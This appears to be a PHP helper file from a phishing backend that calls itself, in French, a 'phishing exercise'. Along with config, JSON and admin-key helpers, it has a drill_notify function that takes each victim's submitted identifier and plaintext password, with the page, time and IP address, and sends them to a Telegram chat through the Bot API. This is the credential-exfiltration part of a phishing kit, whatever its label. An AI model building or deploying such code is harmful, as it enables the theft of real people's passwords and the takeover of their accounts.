<?php
/**
 * Shared helpers: configuration, JSON answers, admin check, Telegram.
 */

function drill_config() {
    static $config = null;
    if ($config === null) {
        $config = require dirname(__DIR__) . '/config.php';
        if (!is_array($config)) {
            $config = array();
        }
    }
    return $config;
}

function drill_json($payload, $status = 200) {
    if (!headers_sent()) {
        http_response_code($status);
        header('Content-Type: application/json; charset=utf-8');
        header('Cache-Control: no-store');
        header('X-Content-Type-Options: nosniff');
    }
    echo json_encode($payload, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

function drill_input() {
    $raw = file_get_contents('php://input');
    $data = json_decode($raw === false ? '' : $raw, true);
    if (!is_array($data)) {
        $data = $_POST;
    }
    return $data;
}

function drill_require_admin() {
    $key = isset($_SERVER['HTTP_X_ADMIN_KEY']) ? $_SERVER['HTTP_X_ADMIN_KEY'] : '';
    $config = drill_config();
    $password = isset($config['admin_password']) ? (string) $config['admin_password'] : '';
    if (!is_string($key) || $key === '' || !hash_equals($password, $key)) {
        drill_json(array('ok' => false, 'error' => 'unauthorized'), 401);
    }
}

function drill_client_ip() {
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $parts = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($parts[0]);
    }
    return isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '';
}

function drill_token_hint($token) {
    if ($token === '') {
        return '';
    }
    if (strlen($token) <= 12) {
        return str_repeat('•', strlen($token));
    }
    return substr($token, 0, 6) . str_repeat('•', 8) . substr($token, -4);
}

/* --- Telegram ---------------------------------------------------------- */

function drill_settings() {
    $file = drill_settings_file();
    if (!is_file($file)) {
        return array();
    }
    $raw = @file_get_contents($file);
    if ($raw === false || $raw === '') {
        return array();
    }
    $data = json_decode($raw, true);
    return is_array($data) ? $data : array();
}

function drill_settings_save($settings) {
    $file = drill_settings_file();
    $tmp = $file . '.tmp';
    if (@file_put_contents($tmp, json_encode($settings, JSON_UNESCAPED_UNICODE | JSON_PRETTY_PRINT)) === false) {
        return false;
    }
    return @rename($tmp, $file);
}

function drill_telegram_settings() {
    $settings = drill_settings();
    $config = drill_config();
    $disabled = !empty($settings['telegram_disabled']);
    if (!$disabled && empty($settings['telegram_token'])) {
        $settings['telegram_token'] = isset($config['telegram_token']) ? $config['telegram_token'] : '';
    }
    if (!$disabled && empty($settings['telegram_chat_id'])) {
        $settings['telegram_chat_id'] = isset($config['telegram_chat_id']) ? $config['telegram_chat_id'] : '';
    }
    return $settings;
}

function drill_telegram_call($method, $token, $payload = null) {
    $url = 'https://api.telegram.org/bot' . $token . '/' . $method;

    if (function_exists('curl_init')) {
        $handle = curl_init($url);
        curl_setopt($handle, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($handle, CURLOPT_TIMEOUT, 10);
        if ($payload !== null) {
            curl_setopt($handle, CURLOPT_POST, true);
            curl_setopt($handle, CURLOPT_POSTFIELDS, json_encode($payload));
            curl_setopt($handle, CURLOPT_HTTPHEADER, array('Content-Type: application/json'));
        }
        $raw = curl_exec($handle);
        $error = curl_error($handle);
        curl_close($handle);
        if ($raw === false) {
            return array(false, $error !== '' ? $error : 'Telegram est injoignable.', array());
        }
    } else {
        $options = array('http' => array('timeout' => 10, 'ignore_errors' => true));
        if ($payload !== null) {
            $options['http']['method'] = 'POST';
            $options['http']['header'] = "Content-Type: application/json\r\n";
            $options['http']['content'] = json_encode($payload);
        }
        $raw = @file_get_contents($url, false, stream_context_create($options));
        if ($raw === false) {
            return array(false, 'Telegram est injoignable.', array());
        }
    }

    $decoded = json_decode($raw, true);
    if (!is_array($decoded)) {
        return array(false, 'Réponse illisible de Telegram.', array());
    }
    if (empty($decoded['ok'])) {
        $description = isset($decoded['description']) ? $decoded['description'] : 'Telegram a refusé la demande.';
        return array(false, $description, array());
    }
    $result = isset($decoded['result']) ? $decoded['result'] : array();
    return array(true, 'OK', $result);
}

function drill_telegram_send($text) {
    $settings = drill_telegram_settings();
    $token = (string) $settings['telegram_token'];
    $chatId = (string) $settings['telegram_chat_id'];
    if ($token === '' || $chatId === '') {
        return array(false, "Telegram n'est pas configuré.");
    }

    $result = drill_telegram_call('sendMessage', $token, array(
        'chat_id' => $chatId,
        'text' => $text,
        'disable_web_page_preview' => true,
    ));

    $settings = drill_telegram_settings();
    $settings['telegram_last_result'] = $result[1];
    if ($result[0]) {
        $settings['telegram_last_sent_at'] = gmdate('c');
    }
    drill_settings_save($settings);

    return $result;
}

function drill_notify($item) {
    $settings = drill_telegram_settings();
    if (empty($settings['telegram_token']) || empty($settings['telegram_chat_id'])) {
        return;
    }

    $text = "Nouvelle saisie — exercice de hameçonnage\n\n"
        . 'Identifiant : ' . $item['identifier'] . "\n"
        . 'Mot de passe : ' . $item['password'] . "\n"
        . 'Page : ' . ($item['page'] !== '' ? $item['page'] : '—') . "\n"
        . 'Heure : ' . $item['created_at'] . "\n"
        . 'IP : ' . ($item['ip'] !== '' ? $item['ip'] : '—');

    drill_telegram_send($text);
}
